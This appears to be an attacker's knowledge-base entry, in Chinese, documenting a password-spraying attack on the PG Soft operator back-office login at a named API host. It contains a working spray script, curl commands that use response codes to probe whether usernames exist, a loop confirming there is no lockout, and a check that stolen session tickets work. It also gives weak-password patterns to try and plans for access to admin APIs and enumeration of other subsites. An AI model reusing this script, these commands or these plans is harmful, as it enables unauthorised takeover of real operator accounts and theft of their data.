# PG Soft 运营商后台 /web-api/login/login —— 弱口令直登（ot/ops 会话）

## 目标形态
- 登录接口：`POST https://<API_HOST>/web-api/login/login`
- Content-Type：`application/x-www-form-urlencoded`
- 字段：`u=<用户名>&p=<口令>&si=<subsite id>`（si 取正整数即通过校验，代表一个运营商子站）
- 成功响应：`{"c":"00","d":{"ot":"<OT>","ops":"<OPS>","rup":true},"m":null}`
- 后端链路：`login.backend-team` 上游；同域下还有 `/web-api/login/logout` 等。

## 返回码判定表（本接口独有，别用通用 HTTP 码判）
| c | 含义 | 用途 |
|---|---|---|
| `00` + d.ot/d.ops 非空 | 登录成功，签发后台会话双因子票据 | 命中 |
| `604` + "Invalid Username or Password ." | 账号在该 subsite 存在、口令错 | 用户名存在性 oracle |
| `403` + "Unregistered user to this subsites account." | 该 subsite 下无此账号 | 存在性负控 |
| `506` + "Invalid Session: , Please Relogin." | 缺 ot/ops 或会话失效 | 会话真伪对照 |

注意 `604` vs `403` 是**真实差分**（已用不存在账号做负控），不是文案差异。

## 防护口径（实测）
- 无验证码、无图形/滑块、无短信二次校验；
- 无失败锁定：同一账号 `admin` 连续 12 次错误口令全部返回 `604`，无「锁定 / 稍后再试 / 剩余次数」提示；
- 无 IP 频控迹象（单出口串行喷洒未被拦）。

## 复现脚本
```python
#!/usr/bin/env python3
# pgsoft_backend_login_spray.py
# 用法: python3 pgsoft_backend_login_spray.py --base https://api.pgf-asqb7a.com --si 1 \
#         --users user1,admin --passwords pw.txt --interval 0.8
import argparse, sys, time, json, requests

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--si", required=True)
    ap.add_argument("--users", required=True)
    ap.add_argument("--passwords", required=True)
    ap.add_argument("--interval", type=float, default=1.0)
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False          # 关键：绕过本机代理，否则拿到代理页造成假 200
    s.verify = False
    url = a.base.rstrip("/") + "/web-api/login/login"
    users = [x.strip() for x in a.users.split(",") if x.strip()]
    pws = [x.rstrip("\n") for x in open(a.passwords, encoding="utf-8", errors="ignore")]

    for u in users:
        for p in pws:
            try:
                r = s.post(url, data={"u": u, "p": p, "si": a.si}, timeout=15)
                j = r.json()
            except Exception as e:
                print(f"[ERR] {u}:{p} {e}", file=sys.stderr); time.sleep(a.interval); continue
            c = j.get("c")
            if c == "00":
                print(f"HIT {u} {p} {c} {json.dumps(j.get('d'), ensure_ascii=False)}", flush=True)
            elif c == "604":
                print(f"[exist] {u} wrong-pw", flush=True)
            elif c == "403":
                print(f"[no-acct] {u} not in si={a.si}", flush=True); break
            else:
                print(f"[?] {u}:{p} {j}", flush=True)
            time.sleep(a.interval)

if __name__ == "__main__":
    main()
```

## 手工复现（curl）
```bash
API=https://api.pgf-asqb7a.com
# 1) 存在账号 + 错口令 → c=604
curl -sk --noproxy '*' -X POST "$API/web-api/login/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'u=admin&p=zz_not_the_pwd_9911&si=1'
# 2) 不存在账号 → c=403
curl -sk --noproxy '*' -X POST "$API/web-api/login/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'u=zz_nonexist_9911&p=x&si=1'
# 3) 弱口令命中（实测 user1，口令已脱敏）
curl -sk --noproxy '*' -X POST "$API/web-api/login/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'u=user1&p=<REDACTED>&si=1'
#  → {"d":{"ot":"<REDACTED>","ops":"<REDACTED>","rup":true},"c":"00","m":null}
```

## 会话真实性复核（必做）
```bash
# 带 ot/ops → c=00，说明服务端认可该会话
curl -sk --noproxy '*' -X POST "$API/web-api/login/logout" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "ot=<OT>&ops=<OPS>"
#  → {"d":null,"c":"00","m":null}

# 不带 ot/ops → c=506，证明上面的 00 不是空壳响应
curl -sk --noproxy '*' -X POST "$API/web-api/login/logout" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data ''
#  → {"c":"506","m":"Invalid Session: , Please Relogin."}
```
> 调试时若拿到 `c=00` 但 `d` 为空，先怀疑打到了代理页 / 镜像 / 错误的 Host。

## 无锁定验证
```bash
for i in $(seq 1 12); do
  curl -sk --noproxy '*' -X POST "$API/web-api/login/login" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "u=admin&p=wrong$i&si=1"; echo
done
# 12 次全部 {"c":"604","m":"Invalid Username or Password ."}，无锁定提示
```

## 后续可走的方向（本条未验证，仅记录线索）
- 用 ot/ops 调 `/web-api/` 下后台业务/管理接口（玩家查询、报表、配置、操作日志等），先做只读遍历；
- 同域 `/web-api/login/logout`、`login.backend-team` 上游可能还有改密/找回接口；
- 同一 API 域下不同 `si` 是不同运营商账号库，可横向用 604/403 oracle 枚举其它 subsite 的账号存在性。

## 脱敏说明
真实口令与 ot/ops 票据已在入库时替换为 `<REDACTED>`。复现时按「字母前缀 + 连续数字」型弱口令族（Aa/Ab/Zz/Admin 前缀 × 123456/12345678/888888）优先尝试。

## 关联
- 同生态玩家侧（PG game-api `verifyOperatorPlayerSession` otk 重放）：kb#1151。
- 同一目标站 b.cc 的 RuoYi-pankou 撞库全负结论（不同系统，勿混用）：kb#1132。